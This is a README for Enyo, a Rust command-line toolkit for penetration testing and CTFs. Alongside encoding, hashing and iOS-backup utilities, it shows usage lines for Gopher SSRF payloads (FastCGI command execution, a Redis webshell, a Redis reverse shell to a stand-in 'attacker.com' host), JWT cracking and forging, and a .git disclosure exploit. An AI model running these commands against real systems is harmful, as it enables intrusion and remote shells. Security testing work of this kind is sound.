<p align="center">
  <img src="https://img.shields.io/badge/Rust-2021-orange?logo=rust" alt="Rust 2021">
  <img src="https://img.shields.io/badge/License-MIT-blue" alt="MIT License">
  <img src="https://img.shields.io/badge/Version-0.1.2-green" alt="Version">
</p>

<h1 align="center">⚔️ Enyo</h1>

<p align="center">
  <b>The Cyber Swiss Army Knife for Terminal</b>
</p>

<p align="center">
  A powerful command-line toolkit built with Rust, providing various security and encoding utilities for penetration testing, CTF competitions, and daily development tasks.
</p>

---

## ✨ Features

### 🔐 Encoding & Decoding

| Command | Alias | Description                                           |
| ------- | ----- | ----------------------------------------------------- |
| `basex` | `bx`  | Base encoding/decoding (Base16/32/36/58/62/64/91/100) |
| `basic` | -     | URL encode/decode, Hex, ASCII, XOR, Random string     |

### 🔒 Cryptography

| Command   | Alias | Description                                                              |
| --------- | ----- | ------------------------------------------------------------------------ |
| `hash`    | -     | Hash functions (MD2/4/5, SHA1/2/3, RIPEMD160, bcrypt, MySQL, NTLM, HMAC) |
| `hashpow` | `pow` | Hash Proof of Work brute force (MD5/SHA1)                                |
| `encrypt` | `enc` | File encryption with AES-CTR                                             |

### 🔑 Authentication

| Command   | Alias | Description                   |
| --------- | ----- | ----------------------------- |
| `jwttool` | `jwt` | JWT Print/Crack/Modify/Create |

### 🌐 Network & Security

| Command   | Alias | Description                                        |
| --------- | ----- | -------------------------------------------------- |
| `gopher`  | `gop` | Generate Gopher SSRF payloads (FastCGI/HTTP/Redis) |
| `githack` | `gh`  | Git folder disclosure exploit tool                 |

### 🛠️ Utilities

| Command      | Alias  | Description                       |
| ------------ | ------ | --------------------------------- |
| `timestamp`  | `ts`   | Parse and convert timestamps      |
| `qrcode`     | `qr`   | QR code generate and parse        |
| `parser`     | -      | Parse DS_Store, /proc/net files   |
| `xapple`     | -      | Export files from iOS backups     |
| `completion` | `comp` | Generate shell completion scripts |

---

## 📦 Installation

### From Source

```bash
# Clone the repository
git clone https://github.com/virzz/enyo-rs.git
cd enyo-rs

# Build release version
cargo build --release

# Install to ~/.cargo/bin
cargo install --path . --bin enyo
```

### Via Homebrew (macOS)

```bash
brew tap virzz/enyo
brew install enyo
```

Enyo no longer bundles `llmapi`. If you need the proxy, install [llmapi-rs](https://github.com/virzz/llmapi-rs) separately and invoke `llmapi` directly.

---

## 🚀 Quick Start

### iOS Backup Export

```bash
# Find local iOS backups in the system's standard directories
enyo xapple backups

# Inspect a backup using its UUID prefix (info is the default)
enyo xapple 00008110 info
enyo xapple 00008110

# List matching files (reads only the decrypted manifest)
enyo xapple 00008110 list --domain HomeDomain --path Library/SMS

# UUID prefixes also work for export
enyo xapple 00008110 -o ./ios-export

# Export to ~/.cache/enyo/xapple/<full-uuid> instead
enyo xapple 00008110 export

# Export an unencrypted Finder/iTunes backup to a new directory
enyo xapple /path/to/DEVICE_UDID -o ./ios-export

# Encrypted backups prompt for a password without echo when credentials are omitted
enyo xapple /path/to/DEVICE_UDID -o ./ios-export

# Supply credentials through the environment (or --password) to skip the prompt
XAPPLE_PASSWORD='backup-password' enyo xapple /path/to/DEVICE_UDID -o ./ios-export

# Export a specific file or directory from one domain
enyo xapple /path/to/DEVICE_UDID -o ./messages \
  --domain HomeDomain --path Library/SMS

# Use a pre-derived hexadecimal key instead of a password
XAPPLE_KEY='hex-key' enyo xapple /path/to/DEVICE_UDID -o ./ios-export
```

`list` caches only the decrypted manifest; `export` also decrypts the selected
payload files into `~/.cache/enyo/xapple/<full-uuid>`, creating directories
automatically. Use `--app` to decrypt/export only `AppDomain*` (including groups
and plugins), or `--sys` for all other domains. These flags are mutually
exclusive; omitting both selects all domains. For example:

```bash
enyo xapple 00008110 export --app
enyo xapple 00008110 list --sys
```

The cache includes a plaintext `Manifest.db`, an unencrypted `Manifest.plist`,
and a `.source` stamp. `Manifest.db` is decrypted straight into the cache, so no
plaintext backup data is left behind in the system temp directory. The stamp
records the size and modification time of the
source `Manifest.plist` and `Manifest.db`, so a newer backup of the same device
rebuilds the cache instead of reusing stale paths or file contents. Cached
directories are restricted to the current user (`0700` on Unix).
Lists are queried from `Manifest.db`; no separate `.list` file is used.
Cached files use `<first-two-fileID-characters>/<fileID>` to avoid case collisions.
Directories and symlinks are not exported as entries. `--domain`, `--path`,
`--app`, and `--sys` limit both what is listed and what is decrypted.
`export -o` copies selected files into the given directory in
`domain/relativePath` layout, creating it and its parents when needed. Without
`-o`, export returns the cache directory.

Existing atomically published cached files are reused without authentication.
Manifest sizes can differ from snapshot sizes; decrypted data is retained in full.
Missing files in the selected scope are decrypted atomically,
retaining completed files for retries. App and system exports accumulate in the
same cache. Files already present in an `export -o` directory are left untouched,
so an interrupted copy can be resumed by running the same command again. Source
backups are read without modification.

Successfully verified passwords (from the prompt, `--password`, or
`XAPPLE_PASSWORD`) are saved as plaintext in
`~/.config/enyo/xapple/.<full-uuid>` (directory mode `0700`, file mode `0600` on
Unix). Explicit credentials take precedence over the cache. Otherwise the cached
password is used, and a stale password triggers a new prompt. Credentials are
ignored for unencrypted backups. Failed passwords and derived keys are never
saved. Delete the password file to clear it.

This command uses `crabapple` (GPL-3.0-or-later).

`xapple backups` checks `~/Library/Application Support/MobileSync/Backup` on
macOS. On Windows it checks `%USERPROFILE%\Apple\MobileSync\Backup` and
`%APPDATA%\Apple Computer\MobileSync\Backup`. It lists device names, iOS versions,
UDIDs, encryption status, and backup paths without asking for a password.
Systems without a standard iOS backup directory report no backups found.
UUID prefixes are matched without case sensitivity and must identify one backup;
ambiguous matches report candidate paths. `info` reads metadata without a password.
`list` shows file IDs, domains, relative paths, and sizes and supports the same
domain/path filters and authentication options as export. Full backup paths can
also be used with `info` and `list`.
Delete the decrypted backup directory to force decryption again, for example
after the original backup has changed. Legacy `.list` files are ignored.

### Base Encoding

```bash
# Base64 encode
enyo basex b64e "Hello World"
# Output: SGVsbG8gV29ybGQ=

# Base64 decode
enyo bx b64d "SGVsbG8gV29ybGQ="
# Output: Hello World

# Auto-detect and decode (fuzzing mode)
enyo bx "SGVsbG8gV29ybGQ="
```

### Hash Calculation

```bash
# MD5 hash
enyo hash md5 "password"
# Output: 5f4dcc3b5aa765d61d8327deb882cf99

# SHA256 hash
enyo hash sha2 -t 256 "password"

# SHA256 with HMAC
enyo hash sha2 -t 256 -s "secret_key" "message"

# bcrypt generate
enyo hash bcrypt gen "password"

# MySQL password hash
enyo hash mysql5 "password"
```

### JWT Tools

```bash
# Print JWT content
enyo jwt jwtp "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."

# Modify JWT claims
enyo jwt jwtm -t "token" -c "role=admin" -s "secret"

# Crack JWT secret
enyo jwt jwtc -t "token" -m 1 -l 6

# Create new JWT
enyo jwt jwtg -c "name=test" -c "role=admin" -s "secret"
```

### Gopher SSRF Payloads

```bash
# FastCGI exploit payload
enyo gopher fastcgi -t "127.0.0.1:9000" -c "id"

# Redis write webshell
enyo gopher webshell -t "127.0.0.1:6379" -n "shell.php"

# Redis reverse shell
enyo gopher reverse -t "127.0.0.1:6379" -r "attacker.com:4444"
```

### Git Hack

```bash
# Exploit .git folder disclosure
enyo githack "http://example.com/.git/"
```

### Basic Utilities

```bash
# URL encode
enyo basic urle "hello world"
# Output: hello%20world

# Hex to string
enyo basic h2s "48656c6c6f"
# Output: Hello

# Generate random string
enyo basic rstr 16 -x  # 16 chars hex string

# XOR two strings
enyo basic xor "aaaa" "1111"
```

### File Encryption

```bash
# Encrypt file
enyo encrypt -k "12345678901234567890123456789012" file.txt

# Check if file is encrypted
enyo encrypt -c file.txt
```

### Timestamp

Supplied datetimes are interpreted in UTC, and negative Unix seconds are accepted. An invalid input or format fails the entire batch without partial output.

```bash
# Get current timestamp
enyo ts

# Parse timestamp to datetime
enyo ts 1736441819
# Output: 2025-01-09 16:56:59

# Parse datetime to timestamp
enyo ts "2025-01-09 16:56:59"
# Output: 1736441819
```

### QR Code

```bash
# Generate QR code to terminal
enyo qr qrgen "https://example.com"

# Generate QR code to file
enyo qr qrgen -o qrcode.png "https://example.com"

# Binary string to QR code
enyo qr qrbs "100110101001..."
```

---

## 🔧 Shell Completion

Generate shell completion scripts:

```bash
# Bash
enyo completion bash > ~/.bash_completion.d/enyo

# Zsh
enyo completion zsh > ~/.zfunc/_enyo

# Fish
enyo completion fish > ~/.config/fish/completions/enyo.fish

# PowerShell
enyo completion powershell > enyo.ps1
```

---

## 📖 Workspace Crates

The CLI and command modules are organized as a Cargo workspace:

```bash
# Build the main CLI
cargo build --release

# Test all workspace members
cargo test --workspace
```

- `src`: source directory for the root `enyo` package
- `crates/core`: shared input/output and action traits
- `crates/*`: one library crate per command module

---

## 🧪 Development

```bash
# Run tests
cargo test

# Run clippy
cargo clippy

# Format code
cargo fmt

# Build documentation
cargo doc --open
```

---

## 📜 License

This project is licensed under the MIT License - see the [LICENSE](LICENSE) file for details.

---

<p align="center">
  <i>Named after Enyo (Ἐνυώ) - the Greek goddess of war and destruction</i>
</p>
